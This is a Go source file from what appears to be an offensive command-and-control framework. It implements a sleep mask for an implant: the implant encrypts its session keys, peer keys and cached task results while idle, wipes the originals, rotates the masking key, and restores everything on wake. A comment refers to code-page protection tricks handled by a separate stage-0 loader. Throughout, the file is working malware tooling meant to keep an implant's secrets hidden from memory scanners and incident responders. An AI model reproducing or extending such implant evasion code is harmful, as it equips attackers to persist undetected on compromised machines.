package main

import (
	"bytes"
	"crypto/rand"
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"unsafe"

	"github.com/flynn/noise"
	"golang.org/x/crypto/chacha20poly1305"

	"github.com/cyberstrike/cyberstrike/internal/noisechan"
)

// Sleep memory mask: before an idle sleep the Workhorse seals its transient
// key material (Noise transport cipher states, static/peer/gate keys, cached
// retransmit payloads) into an XChaCha20-Poly1305 blob under an ephemeral
// key pinned with protectSensitiveBytes, then zeroes/drops the originals. On
// wake the blob is decrypted back into freshly allocated state and the key,
// ciphertext and plaintext scratch buffers are zeroed.
//
// Full code-page RWX flipping (Ekko/Foliage) is intentionally left to the
// native Ghost Stage-0 loader: the Go runtime keeps its own threads, so page
// protection churn here would risk the whole process.

var (
	sleepMaskAAD = []byte("cyberstrike/workhorse/sleepmask/v1")
	sleepRingAAD = []byte("cyberstrike/workhorse/sleepmask/ring/v1")
)

const sleepStateVersion = byte(1)

type sleepGuard struct {
	key     []byte
	unlock  func()
	sealed  []byte
	ringIDs []string
}

func writeSleepField(buf *bytes.Buffer, b []byte) {
	var l [4]byte
	binary.BigEndian.PutUint32(l[:], uint32(len(b)))
	buf.Write(l[:])
	buf.Write(b)
}

func writeSleepCipher(buf *bytes.Buffer, cs *noise.CipherState) {
	if cs == nil {
		buf.WriteByte(0)
		return
	}
	buf.WriteByte(1)
	key := cs.UnsafeKey()
	buf.Write(key[:])
	zeroBytes(key[:])
	var n [8]byte
	binary.BigEndian.PutUint64(n[:], cs.Nonce())
	buf.Write(n[:])
}

func serializeSleepState(c *implantClient) []byte {
	var buf bytes.Buffer
	buf.WriteByte(sleepStateVersion)
	writeSleepCipher(&buf, c.send)
	writeSleepCipher(&buf, c.recv)
	writeSleepField(&buf, c.static.Private)
	writeSleepField(&buf, c.static.Public)
	writeSleepField(&buf, c.peerStatic)
	writeSleepField(&buf, c.previousPeerStatic)
	writeSleepField(&buf, c.edgeKey)
	writeSleepField(&buf, c.coldRootPubKey)
	return buf.Bytes()
}

func readSleepCipher(r *bytes.Reader) (*noise.CipherState, error) {
	var flag [1]byte
	if _, err := io.ReadFull(r, flag[:]); err != nil {
		return nil, err
	}
	if flag[0] == 0 {
		return nil, nil
	}
	var key [32]byte
	if _, err := io.ReadFull(r, key[:]); err != nil {
		return nil, err
	}
	defer zeroBytes(key[:])
	var nb [8]byte
	if _, err := io.ReadFull(r, nb[:]); err != nil {
		return nil, err
	}
	return noise.UnsafeNewCipherState(noisechan.CipherSuite(), key, binary.BigEndian.Uint64(nb[:])), nil
}

func readSleepField(r *bytes.Reader) ([]byte, error) {
	var l [4]byte
	if _, err := io.ReadFull(r, l[:]); err != nil {
		return nil, err
	}
	n := binary.BigEndian.Uint32(l[:])
	if n > 1<<20 {
		return nil, errors.New("sleep mask field too large")
	}
	out := make([]byte, n)
	if n > 0 {
		if _, err := io.ReadFull(r, out); err != nil {
			return nil, err
		}
	}
	return out, nil
}

func restoreSleepState(c *implantClient, plain []byte) error {
	r := bytes.NewReader(plain)
	ver, err := r.ReadByte()
	if err != nil {
		return err
	}
	if ver != sleepStateVersion {
		return fmt.Errorf("sleep mask state version %d unsupported", ver)
	}
	send, err := readSleepCipher(r)
	if err != nil {
		return err
	}
	recv, err := readSleepCipher(r)
	if err != nil {
		wipeCipherState(send)
		return err
	}
	fields := make([][]byte, 6)
	for i := range fields {
		fields[i], err = readSleepField(r)
		if err != nil {
			wipeCipherState(send)
			wipeCipherState(recv)
			return err
		}
	}
	if r.Len() != 0 {
		return errors.New("sleep mask state has trailing bytes")
	}
	c.send, c.recv = send, recv
	c.static.Private, c.static.Public = fields[0], fields[1]
	c.peerStatic, c.previousPeerStatic = fields[2], fields[3]
	c.edgeKey = fields[4]
	c.coldRootPubKey = fields[5]
	return nil
}

// wipeCipherState zeroes the entire CipherState struct (including its inline
// 32-byte key and nonce) before the pointer is dropped. The bright side of
// zeroing the interface fields first is that the old AEAD object becomes
// unreachable as soon as the pointer is cleared.
func wipeCipherState(cs *noise.CipherState) {
	if cs == nil {
		return
	}
	raw := unsafe.Slice((*byte)(unsafe.Pointer(cs)), unsafe.Sizeof(*cs))
	for i := range raw {
		raw[i] = 0
	}
}

func ringPayloadNonce(taskID string) []byte {
	sum := sha256.Sum256([]byte("cyberstrike/workhorse/sleepmask/ring|" + taskID))
	nonce := make([]byte, chacha20poly1305.NonceSizeX)
	copy(nonce, sum[:chacha20poly1305.NonceSizeX])
	return nonce
}

// sealSleepState encrypts the client's sensitive state and cached result
// payloads, then zeroes/replaces the in-memory originals. On any error before
// the encryption succeeds the client is left untouched.
func sealSleepState(c *implantClient, ring *executedRing) (*sleepGuard, error) {
	if c == nil {
		return nil, errors.New("sleep mask: nil client")
	}
	plain := serializeSleepState(c)
	defer zeroBytes(plain)
	key := make([]byte, chacha20poly1305.KeySize)
	if _, err := rand.Read(key); err != nil {
		return nil, err
	}
	unlock := protectSensitiveBytes(key)
	nonce := make([]byte, chacha20poly1305.NonceSizeX)
	if _, err := rand.Read(nonce); err != nil {
		unlock()
		return nil, err
	}
	aead, err := chacha20poly1305.NewX(key)
	if err != nil {
		unlock()
		return nil, err
	}
	sealed := make([]byte, len(nonce)+len(plain)+aead.Overhead())
	copy(sealed, nonce)
	sealed = aead.Seal(sealed[:len(nonce)], nonce, plain, sleepMaskAAD)
	g := &sleepGuard{key: key, unlock: unlock, sealed: sealed}

	// Wipe and drop client key material only after the sealed blob exists.
	wipeCipherState(c.send)
	wipeCipherState(c.recv)
	c.send, c.recv = nil, nil
	zeroBytes(c.static.Private)
	zeroBytes(c.static.Public)
	zeroBytes(c.peerStatic)
	zeroBytes(c.previousPeerStatic)
	zeroBytes(c.edgeKey)
	zeroBytes(c.coldRootPubKey)
	c.static.Private, c.static.Public = nil, nil
	c.peerStatic, c.previousPeerStatic = nil, nil
	c.edgeKey, c.coldRootPubKey = nil, nil

	if ring != nil {
		ring.mu.Lock()
		for id, res := range ring.m {
			if res == nil || len(res.GetPayload()) == 0 {
				continue
			}
			n := ringPayloadNonce(id)
			ct := aead.Seal(nil, n, res.Payload, sleepRingAAD)
			zeroBytes(res.Payload)
			res.Payload = ct
			g.ringIDs = append(g.ringIDs, id)
		}
		ring.mu.Unlock()
	}
	return g, nil
}

// Rotate re-encrypts the sealed sleep blob and cached ring payloads under a
// fresh ephemeral XChaCha20-Poly1305 key while the client state stays masked.
// The previous pinned key is released (zeroed) only after the new blob and
// ring payloads are fully written; on error the guard is left unchanged.
func (g *sleepGuard) Rotate(ring *executedRing) error {
	if g == nil || len(g.key) != chacha20poly1305.KeySize ||
		len(g.sealed) < chacha20poly1305.NonceSizeX+chacha20poly1305.Overhead {
		return errors.New("sleep mask: guard is not sealed")
	}
	oldAEAD, err := chacha20poly1305.NewX(g.key)
	if err != nil {
		return err
	}
	nonce := g.sealed[:chacha20poly1305.NonceSizeX]
	plain, err := oldAEAD.Open(nil, nonce, g.sealed[chacha20poly1305.NonceSizeX:], sleepMaskAAD)
	if err != nil {
		return fmt.Errorf("sleep mask rotate decrypt: %w", err)
	}
	defer zeroBytes(plain)

	newKey := make([]byte, chacha20poly1305.KeySize)
	if _, err := rand.Read(newKey); err != nil {
		return err
	}
	newUnlock := protectSensitiveBytes(newKey)
	releaseNew := func() {
		if newUnlock != nil {
			newUnlock()
			newUnlock = nil
		} else {
			zeroBytes(newKey)
		}
	}
	newAEAD, err := chacha20poly1305.NewX(newKey)
	if err != nil {
		releaseNew()
		return err
	}
	newNonce := make([]byte, chacha20poly1305.NonceSizeX)
	if _, err := rand.Read(newNonce); err != nil {
		releaseNew()
		return err
	}
	newSealed := make([]byte, len(newNonce), len(newNonce)+len(plain)+newAEAD.Overhead())
	copy(newSealed, newNonce)
	newSealed = newAEAD.Seal(newSealed, newNonce, plain, sleepMaskAAD)

	// Re-encrypt cached ring payloads under the new key, keeping each task's
	// deterministic nonce. Prepare every ciphertext before mutating the ring.
	if ring != nil && len(g.ringIDs) > 0 {
		ring.mu.Lock()
		reencrypted := make([][]byte, len(g.ringIDs))
		for i, id := range g.ringIDs {
			res := ring.m[id]
			if res == nil || len(res.GetPayload()) == 0 {
				continue
			}
			n := ringPayloadNonce(id)
			pt, derr := oldAEAD.Open(nil, n, res.Payload, sleepRingAAD)
			if derr != nil {
				ring.mu.Unlock()
				for _, b := range reencrypted {
					if b != nil {
						zeroBytes(b)
					}
				}
				zeroBytes(newSealed)
				releaseNew()
				return fmt.Errorf("sleep mask rotate ring %s: %w", id, derr)
			}
			ct := newAEAD.Seal(nil, n, pt, sleepRingAAD)
			zeroBytes(pt)
			reencrypted[i] = ct
		}
		for i, id := range g.ringIDs {
			if reencrypted[i] == nil {
				continue
			}
			if res := ring.m[id]; res != nil {
				zeroBytes(res.Payload)
				res.Payload = reencrypted[i]
			}
		}
		ring.mu.Unlock()
	}

	// Commit: release the previous protected key and swap in the new material.
	if g.unlock != nil {
		g.unlock()
	} else {
		zeroBytes(g.key)
	}
	zeroBytes(g.sealed)
	g.key = newKey
	g.unlock = newUnlock
	g.sealed = newSealed
	return nil
}

// Restore decrypts the sleep blob back into freshly allocated client fields
// and cached ring payloads. On success call Destroy to zero the ephemeral key
// and ciphertext.
func (g *sleepGuard) Restore(c *implantClient, ring *executedRing) error {
	if g == nil {
		return nil
	}
	if c == nil {
		return errors.New("sleep mask: nil client")
	}
	aead, err := chacha20poly1305.NewX(g.key)
	if err != nil {
		return err
	}
	if len(g.sealed) < chacha20poly1305.NonceSizeX+aead.Overhead() {
		return errors.New("sleep mask: sealed state truncated")
	}
	nonce := g.sealed[:chacha20poly1305.NonceSizeX]
	plain, err := aead.Open(nil, nonce, g.sealed[chacha20poly1305.NonceSizeX:], sleepMaskAAD)
	if err != nil {
		return fmt.Errorf("sleep mask decrypt: %w", err)
	}
	defer zeroBytes(plain)
	if err := restoreSleepState(c, plain); err != nil {
		return err
	}
	if ring != nil && len(g.ringIDs) > 0 {
		ring.mu.Lock()
		for _, id := range g.ringIDs {
			res := ring.m[id]
			if res == nil {
				continue
			}
			n := ringPayloadNonce(id)
			pt, derr := aead.Open(nil, n, res.Payload, sleepRingAAD)
			if derr != nil {
				ring.mu.Unlock()
				return fmt.Errorf("sleep mask ring payload %s: %w", id, derr)
			}
			zeroBytes(res.Payload)
			res.Payload = pt
		}
		ring.mu.Unlock()
	}
	g.ringIDs = nil
	return nil
}

// Destroy zeros the ephemeral sleep key and sealed blob and releases the
// working-set lock obtained by protectSensitiveBytes.
func (g *sleepGuard) Destroy() {
	if g == nil {
		return
	}
	zeroBytes(g.sealed)
	g.sealed = nil
	zeroBytes(g.key)
	if g.unlock != nil {
		g.unlock()
		g.unlock = nil
	}
	g.key = nil
	g.ringIDs = nil
}
